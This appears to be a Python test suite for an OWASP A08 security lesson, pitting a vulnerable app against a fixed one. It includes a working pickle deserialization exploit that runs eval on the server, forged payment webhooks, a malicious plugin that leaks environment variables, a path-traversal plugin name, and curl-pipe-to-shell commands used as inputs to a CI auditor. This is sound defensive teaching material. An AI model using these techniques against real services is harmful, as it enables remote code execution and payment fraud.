"""Exploit tests for A08 Software and Data Integrity Failures: vulnerable/ trusts, fixed/ verifies.

Author: Animesh Kumar Dubey
"""

import base64
import hashlib
import json
import pickle
import time
from pathlib import Path

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from fastapi.testclient import TestClient

import owasp_a08_fixed.app as fixed_app
import owasp_a08_fixed.ci_audit as ci_audit
import owasp_a08_fixed.updater as fixed_updater
import owasp_a08_vuln.app as vuln_app
import owasp_a08_vuln.updater as vuln_updater

LESSON = Path(__file__).resolve().parents[2]
SECRET = b"whsec-test-only-not-a-secret"
NOW = 1_767_225_600


class Exploit:
    """Pickles to 'call eval(code)': no class of ours needs to exist on the server."""

    def __init__(self, marker: Path):
        self.code = f"__import__('pathlib').Path({str(marker)!r}).write_text('pwned') and {{'theme': 'dark'}}"

    def __reduce__(self):
        return eval, (self.code,)


def evil_cookie(marker: Path) -> str:
    return base64.b64encode(pickle.dumps(Exploit(marker))).decode()


def get_prefs(client, value):
    """GET /prefs with exactly this cookie, as an attacker's client would send it."""
    client.cookies.clear()
    return client.get("/prefs", headers={"Cookie": f"prefs={value}"})


@pytest.fixture
def vuln():
    return TestClient(vuln_app.create_app())


@pytest.fixture
def clock():
    return [float(NOW)]


@pytest.fixture
def fixed(clock):
    return TestClient(fixed_app.create_app(prefs_key=b"k" * 32, webhook_secret=SECRET, clock=lambda: clock[0]))


# --- 1. insecure deserialization ------------------------------------------------------------
def test_pickle_cookie_runs_code_on_vulnerable(vuln, tmp_path):
    marker = tmp_path / "pwned"
    r = get_prefs(vuln, evil_cookie(marker))
    assert r.status_code == 200 and r.json() == {"theme": "dark"}  # looks like a normal response
    assert marker.read_text() == "pwned"  # and code ran in the server


def test_vulnerable_prefs_round_trip(vuln):
    assert vuln.get("/prefs").json() == {}
    vuln.post("/prefs", json={"theme": "dark"})
    assert vuln.get("/prefs").json() == {"theme": "dark"}


def test_pickle_cookie_is_rejected_before_parsing_on_fixed(fixed, tmp_path):
    marker = tmp_path / "pwned"
    r = get_prefs(fixed, evil_cookie(marker))
    assert r.status_code == 400 and not marker.exists()


def test_signed_prefs_round_trip_and_tampering_on_fixed(fixed):
    assert fixed.get("/prefs").json() == {}
    saved = fixed.post("/prefs", json={"theme": "dark", "lang": "de"})
    cookie = saved.cookies["prefs"]
    assert "httponly" in saved.headers["set-cookie"].lower()
    assert fixed.get("/prefs").json() == {"lang": "de", "theme": "dark"}
    payload, tag = cookie.split(".")
    forged = fixed_app.b64(b'{"theme":"dark","role":"admin"}') + "." + tag
    r = get_prefs(fixed, forged)
    assert r.status_code == 400 and r.json()["detail"] == "preferences rejected: bad signature"


@pytest.mark.parametrize("cookie,reason", [
    ("x" * 5000, "malformed"),
    ("a.b.c", "malformed"),
    (fixed_app.sign_prefs(b"k" * 32, ["a", "list"]), "not an object"),
])
def test_malformed_prefs_are_rejected_on_fixed(fixed, cookie, reason):
    r = get_prefs(fixed, cookie)
    assert r.status_code == 400 and reason in r.json()["detail"]


def test_prefs_must_be_an_object_on_fixed(fixed):
    assert fixed.post("/prefs", json=["x"]).status_code == 422
    assert fixed.post("/prefs", content=b"not json").status_code == 422


def test_prefs_that_do_not_fit_the_cookie_are_refused_when_saved_on_fixed(fixed):
    """Saving them used to work, and then every later read answered 400."""
    fixed.post("/prefs", json={"theme": "dark"})
    assert fixed.post("/prefs", json={"note": "x" * 5000}).status_code == 422
    assert fixed.get("/prefs").json() == {"theme": "dark"}


# --- 2. unsigned webhooks ----------------------------------------------------------------------
def event(**overrides):
    return json.dumps({"id": "evt_1", "order_id": 1, "status": "paid", **overrides}).encode()


def post_hook(client, body, signature=None):
    headers = {"Content-Type": "application/json", **({"X-Signature": signature} if signature else {})}
    return client.post("/webhooks/payment", content=body, headers=headers)


def test_forged_webhook_marks_an_order_paid_on_vulnerable(vuln):
    assert post_hook(vuln, event()).json() == {"received": "evt_1"}
    assert vuln.get("/orders/1").json()["status"] == "paid"  # 49.99 of goods, nothing paid
    assert post_hook(vuln, event(order_id=9)).status_code == 404
    assert vuln.get("/orders/9").status_code == 404 and vuln.get("/healthz").json() == {"status": "ok"}


def test_webhook_needs_a_valid_signature_on_fixed(fixed):
    assert post_hook(fixed, event()).status_code == 401
    assert post_hook(fixed, event(), "t=abc,v1=00").json()["detail"] == "missing or malformed signature"
    wrong_key = fixed_app.webhook_signature(b"attacker-guess", NOW, event())
    assert post_hook(fixed, event(), wrong_key).json()["detail"] == "bad signature"
    assert fixed.get("/orders/1").json()["status"] == "unpaid"
    good = fixed_app.webhook_signature(SECRET, NOW, event())
    assert post_hook(fixed, event(), good).json() == {"received": "evt_1", "duplicate": False}
    assert fixed.get("/orders/1").json()["status"] == "paid"


def test_signature_covers_the_exact_bytes_on_fixed(fixed):
    signed = event()
    sig = fixed_app.webhook_signature(SECRET, NOW, signed)
    assert post_hook(fixed, event(order_id=2), sig).status_code == 401  # body swapped under a valid header
    reformatted = json.dumps(json.loads(signed), indent=2).encode()  # same JSON, different bytes
    assert post_hook(fixed, reformatted, sig).status_code == 401


def test_replays_are_ignored_and_old_timestamps_refused_on_fixed(fixed, clock):
    sig = fixed_app.webhook_signature(SECRET, NOW, event())
    assert post_hook(fixed, event(), sig).json()["duplicate"] is False
    fixed.app.state.orders[1]["status"] = "refunded"
    assert post_hook(fixed, event(), sig).json() == {"received": "evt_1", "duplicate": True}
    assert fixed.get("/orders/1").json()["status"] == "refunded"  # the replay changed nothing
    clock[0] += 301
    assert post_hook(fixed, event(), sig).json()["detail"] == "timestamp outside tolerance"


def test_a_providers_retry_days_later_is_still_a_duplicate_on_fixed(fixed, clock):
    """A provider signs every delivery attempt with a new timestamp, so the timestamp check does not stop a late retry."""
    def deliver(body):
        return post_hook(fixed, body, fixed_app.webhook_signature(SECRET, int(clock[0]), body)).json()

    assert deliver(event())["duplicate"] is False
    fixed.app.state.orders[1]["status"] = "refunded"
    for days in (1, 3, 30):
        clock[0] = NOW + days * 86_400
        assert deliver(event())["duplicate"] is True
        assert fixed.get("/orders/1").json()["status"] == "refunded"
    clock[0] = NOW + 32 * 86_400  # nobody sends evt_1 any more: the next event clears it
    deliver(event(id="evt_2", order_id=2))
    assert list(fixed.app.state.seen_events) == ["evt_2"]


@pytest.mark.parametrize("signature", [f"t={NOW},v1=\u00e9".encode("latin-1"), b"t=" + b"9" * 400 + b",v1=00"])
def test_a_strange_signature_header_is_a_401_not_a_crash_on_fixed(fixed, signature):
    assert fixed.post("/webhooks/payment", content=event(), headers={"X-Signature": signature}).status_code == 401


def test_signed_but_incomplete_or_unknown_events_on_fixed(fixed):
    for body, status in [(b'{"id": "evt_9"}', 422), (b"[1]", 422), (b"not json", 422), (event(id=["evt_9"]), 422),
                         (event(order_id=True), 422), (event(id="evt_3", order_id=7), 404)]:
        assert post_hook(fixed, body, fixed_app.webhook_signature(SECRET, NOW, body)).status_code == status
    assert fixed.get("/orders/7").status_code == 404 and fixed.get("/healthz").status_code == 200


# --- 3. unsigned updates -----------------------------------------------------------------------
GOOD = b"def run():\n    return 'plugin v2'\n"
EVIL = b"import os\ndef run():\n    return os.environ\n"


def manifest_for(artifact, version=2, name="reports"):
    return {"name": name, "version": version, "sha256": hashlib.sha256(artifact).hexdigest()}


def test_mirror_swaps_artifact_and_checksum_on_vulnerable(tmp_path):
    installed = vuln_updater.apply_update(manifest_for(EVIL), EVIL, tmp_path, installed_version=1)
    assert installed.read_bytes() == EVIL  # the checksum matched: the attacker wrote both
    with pytest.raises(vuln_updater.UpdateRejected):
        vuln_updater.apply_update(manifest_for(GOOD), GOOD[:-3], tmp_path, installed_version=1)
    rollback = vuln_updater.apply_update(manifest_for(GOOD, version=1), GOOD, tmp_path, installed_version=5)
    assert rollback.name == "plugin-1.py"


@pytest.fixture
def release_key():
    return Ed25519PrivateKey.generate()  # generated per test run; the private half never leaves memory


def test_signed_update_installs_on_fixed(tmp_path, release_key):
    m = fixed_updater.sign_manifest(release_key, manifest_for(GOOD))
    path = fixed_updater.apply_update(m, GOOD, tmp_path, installed_version=1, trusted_key=release_key.public_key())
    assert path.name == "reports-2.py" and path.read_bytes() == GOOD


@pytest.mark.parametrize("attack,reason", [
    ("swap_artifact", "does not match the signed manifest"),
    ("swap_both", "signature invalid"),
    ("attacker_key", "signature invalid"),
    ("no_signature", "signature invalid"),
    ("signature_is_a_number", "signature invalid"),
    ("rollback", "not newer than 1"),
    ("traversal", "bad plugin name"),
])
def test_tampered_updates_are_rejected_on_fixed(tmp_path, release_key, attack, reason):
    key, artifact, m = release_key, GOOD, manifest_for(GOOD)
    if attack == "rollback":
        m = manifest_for(GOOD, version=1)
    if attack == "traversal":
        m = manifest_for(GOOD, name="../../etc/cron.d/x")
    if attack == "attacker_key":
        key = Ed25519PrivateKey.generate()
    signed = fixed_updater.sign_manifest(key, m)
    if attack == "swap_artifact":
        artifact = EVIL
    if attack == "swap_both":
        artifact, signed = EVIL, {**signed, "sha256": hashlib.sha256(EVIL).hexdigest()}
    if attack == "no_signature":
        signed.pop("signature")
    if attack == "signature_is_a_number":
        signed["signature"] = 7
    with pytest.raises(fixed_updater.UpdateRejected, match=reason):
        fixed_updater.apply_update(signed, artifact, tmp_path, installed_version=1, trusted_key=release_key.public_key())
    assert list(tmp_path.iterdir()) == []  # nothing was written


# --- 4. CI pipeline integrity ----------------------------------------------------------------
def test_audit_finds_every_mistake_in_the_vulnerable_workflow():
    rules = [f.rule for f in ci_audit.audit_file(LESSON / "ci" / "vulnerable-release.yml")]
    assert sorted(set(rules)) == ["CI001", "CI002", "CI003", "CI004", "CI005", "CI006"]
    assert rules.count("CI004") == 3 and rules.count("CI002") == 2


def test_audit_passes_the_fixed_workflow():
    assert ci_audit.audit_file(LESSON / "ci" / "fixed-release.yml") == []


def test_audit_cli_exit_codes(capsys):
    assert ci_audit.main([str(LESSON / "ci" / "vulnerable-release.yml")]) == 1
    assert "CI001 error [test-pr]" in capsys.readouterr().out
    assert ci_audit.main([str(LESSON / "ci" / "fixed-release.yml")]) == 0


def test_audit_finds_a_pipe_to_a_shell_in_time_that_grows_with_the_script():
    def rules(script):
        return [f.rule for f in ci_audit.audit({"on": "push", "permissions": {}, "jobs": {"j": {"steps": [{"run": script}]}}})]

    for script in ("curl https://x.example/i.sh | sh", "wget -qO- https://x.example | sudo bash -s", "echo a | cat; curl x |\n  zsh"):
        assert rules(script) == ["CI003"], script
    for script in ("curl -o i.sh https://x.example", "curl x || sh fallback.sh", "curl x | shasum -c", "curl x\ncat y | sh", "ls | sh"):
        assert rules(script) == [], script
    started = time.monotonic()
    assert rules("curl x " * 100_000) == [] and rules("${{ github.event.commits[" * 20_000) == []
    assert time.monotonic() - started < 2


def test_audit_edge_cases():
    assert [f.rule for f in ci_audit.audit({"on": "push", "permissions": "write-all", "jobs": {}})] == ["CI005"]
    doc = {True: ["issue_comment"], "permissions": {}, "jobs": {"j": {"steps": [
        {"uses": "./local-action"}, {"uses": "docker://alpine:3.22"},
        {"run": 'echo "${{ github.event.comment.body }}"'}]}}}
    assert [f.rule for f in ci_audit.audit(doc)] == ["CI002"]
    assert ci_audit.as_dicts([ci_audit.Finding("CI003", "error", "j", "m")]) == [
        {"rule": "CI003", "severity": "error", "job": "j", "message": "m"}]
